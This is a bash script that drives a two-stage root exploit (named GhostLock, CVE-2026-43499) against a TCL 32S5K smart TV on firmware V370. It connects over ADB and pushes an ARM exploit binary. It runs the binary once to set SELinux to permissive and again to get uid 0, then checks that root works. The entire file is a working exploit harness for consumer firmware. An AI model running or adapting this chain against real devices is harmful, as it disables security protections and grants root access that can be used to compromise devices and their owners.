#!/usr/bin/env bash
set -euo pipefail

# GhostLock Full Root — TCL 32S5K V370
# Two-step: SELinux permissive first, then full root exploit.
# CVE-2026-43499

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
PROJECT_DIR="$(dirname "$SCRIPT_DIR")"
GLR_BIN="$PROJECT_DIR/tools/ghostlock/ghostlock-4.14/build/glr_v370"
GLR_CONF="$PROJECT_DIR/tools/ghostlock/ghostlock-4.14/profiles/tcl32s5k_v370.conf"
REMOTE_DIR="/data/local/tmp"
REMOTE_BIN="$REMOTE_DIR/glr_v370"
REMOTE_CONF="$REMOTE_DIR/glr_v370.conf"
TV=192.168.100.159:5555
TRIES=5
SETTLE_SECS=120
MIN_UPTIME=120

export ADB_VENDOR_KEYS=~/.android/adbkey
ADB="adb -s $TV"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

ok()   { echo -e "${GREEN}[OK]${NC} $*"; }
warn() { echo -e "${YELLOW}[!!]${NC} $*"; }
die()  { echo -e "${RED}[FAIL]${NC} $*"; exit 1; }

echo "======================================"
echo " GhostLock Root — TCL 32S5K V370"
echo "======================================"
echo ""

# --- Pre-flight ---

echo "--- Pre-flight checks ---"

[[ -f "$GLR_BIN" ]]  || die "Binary not found: $GLR_BIN"
[[ -f "$GLR_CONF" ]] || die "Profile not found: $GLR_CONF"

BIN_SIZE=$(stat -c%s "$GLR_BIN")
if (( BIN_SIZE > 200000 )); then
    die "Binary too large (${BIN_SIZE}B) — must be dynamic PIE (~155KB), not static"
fi
ok "Binary OK ($BIN_SIZE bytes, dynamic PIE)"

file_out=$(file "$GLR_BIN")
if [[ "$file_out" != *"ARM"* ]] || [[ "$file_out" != *"shared object"* && "$file_out" != *"pie executable"* ]]; then
    die "Binary is not ARM PIE/shared: $file_out"
fi
ok "Binary format OK (ARM PIE)"

$ADB get-state >/dev/null 2>&1 || {
    adb connect $TV >/dev/null 2>&1; sleep 2
    $ADB get-state >/dev/null 2>&1 || die "ADB: cannot connect to $TV"
}
ok "ADB device connected"

uptime_s=$($ADB shell "cat /proc/uptime" 2>/dev/null | awk '{printf "%d", $1}')
if (( uptime_s < MIN_UPTIME )); then
    wait_s=$(( MIN_UPTIME - uptime_s ))
    warn "TV uptime ${uptime_s}s < ${MIN_UPTIME}s — waiting ${wait_s}s for stability"
    for (( i=wait_s; i>0; i-- )); do
        printf "\r    %3ds remaining..." "$i"
        sleep 1
    done
    printf "\r                          \r"
    ok "Post-boot settle complete"
fi

# --- Push files ---

echo ""
echo "--- Pushing files to TV ---"

$ADB push "$GLR_BIN" "$REMOTE_BIN"
$ADB push "$GLR_CONF" "$REMOTE_CONF"
$ADB shell chmod 755 "$REMOTE_BIN"
ok "Files pushed to $REMOTE_DIR"

# Verify files on device
remote_size=$($ADB shell "stat -c%s $REMOTE_BIN 2>/dev/null" | tr -d '\r')
if [[ "$remote_size" != "$BIN_SIZE" ]]; then
    die "Size mismatch on device: local=$BIN_SIZE remote=$remote_size"
fi
ok "Binary verified on device ($remote_size bytes)"

# --- Check current state (maybe already rooted) ---

echo ""
echo "--- Checking current state ---"

current_enforce=$($ADB shell "cat /sys/fs/selinux/enforce 2>/dev/null" | tr -d '\r' || echo "?")
current_id=$($ADB shell "id" | tr -d '\r')

echo "  SELinux enforce: $current_enforce"
echo "  Current id: $current_id"

already_root=false
if $ADB shell "su -c id" 2>/dev/null | grep -q "uid=0"; then
    already_root=true
    ok "Already rooted! su works."
    echo ""
    $ADB shell su -c id
    $ADB shell su -c getenforce
    echo ""
    echo "Nothing to do. TV is already rooted."
    exit 0
fi

# --- Step 1: SELinux permissive ---

echo ""
echo "======================================"
echo " STEP 1: Disable SELinux"
echo "======================================"
echo ""

if [[ "$current_enforce" == "0" ]]; then
    ok "SELinux already permissive, skipping step 1"
else
    echo "Running: glr_v370 --selinux-only --tries $TRIES"
    echo ""

    $ADB shell "cd $REMOTE_DIR && ./glr_v370 --profile glr_v370.conf --selinux-only --tries $TRIES" || {
        die "Step 1 (SELinux) failed — check TV screen for crash/reboot"
    }

    echo ""

    # Verify SELinux state
    sleep 1
    new_enforce=$($ADB shell "cat /sys/fs/selinux/enforce 2>/dev/null" | tr -d '\r' || echo "?")
    if [[ "$new_enforce" == "0" ]]; then
        ok "SELinux is now PERMISSIVE"
    else
        die "SELinux still enforcing ($new_enforce) after step 1"
    fi
fi

# --- Settle period ---

echo ""
echo "--- Waiting ${SETTLE_SECS}s for kernel to settle ---"
echo "    (prevents heap spray race conditions in step 2)"

for (( i=SETTLE_SECS; i>0; i-- )); do
    printf "\r    %3ds remaining..." "$i"
    sleep 1
done
printf "\r                          \r"
ok "Settle period complete"

# --- Step 2: Full root ---

echo ""
echo "======================================"
echo " STEP 2: Full Root Exploit"
echo "======================================"
echo ""

echo "Running: glr_v370 --tries $TRIES"
echo "  (exploit stays resident — waiting for [ROOT] line then verifying)"
echo ""

# Step 2 never exits (sleep loop keeps su mount alive).
# Run via timeout, capture output, check for success markers.
STEP2_LOG=$(mktemp)
timeout 60 $ADB shell "cd $REMOTE_DIR && ./glr_v370 --profile glr_v370.conf --tries $TRIES" \
    >"$STEP2_LOG" 2>&1 || true

cat "$STEP2_LOG"
echo ""

if grep -q '\[ROOT\] uid=0' "$STEP2_LOG"; then
    ok "Exploit reported uid=0"
else
    rm -f "$STEP2_LOG"
    die "Step 2 (full root) failed — no [ROOT] uid=0 in output"
fi
rm -f "$STEP2_LOG"

# --- Post-root verification ---

echo "--- Post-root verification ---"
echo ""

# ADB may need a reconnect after exploit
sleep 2
adb_ok=false
for attempt in 1 2 3; do
    if $ADB shell "echo ping" >/dev/null 2>&1; then
        adb_ok=true
        break
    fi
    warn "ADB reconnect attempt $attempt..."
    adb disconnect $TV >/dev/null 2>&1 || true
    sleep 3
    adb connect $TV >/dev/null 2>&1 || true
    sleep 2
done
$adb_ok || die "Cannot reconnect ADB after exploit"

if $ADB shell "su -c id" 2>/dev/null | grep -q "uid=0"; then
    ok "FULL ROOT CONFIRMED"
    echo ""
    echo "  $($ADB shell su -c id | tr -d '\r')"
    echo "  SELinux: $($ADB shell su -c getenforce | tr -d '\r')"
    echo "  Kernel:  $($ADB shell su -c uname -r | tr -d '\r')"
    echo ""
    echo -e "${GREEN}======================================"
    echo " ROOT SUCCESS"
    echo -e "======================================${NC}"
    echo ""
    echo "Root is TEMPORARY — lost on reboot."
    echo "Use 'adb shell su -c <cmd>' for root commands."
else
    die "su not working after exploit — root may have failed"
fi
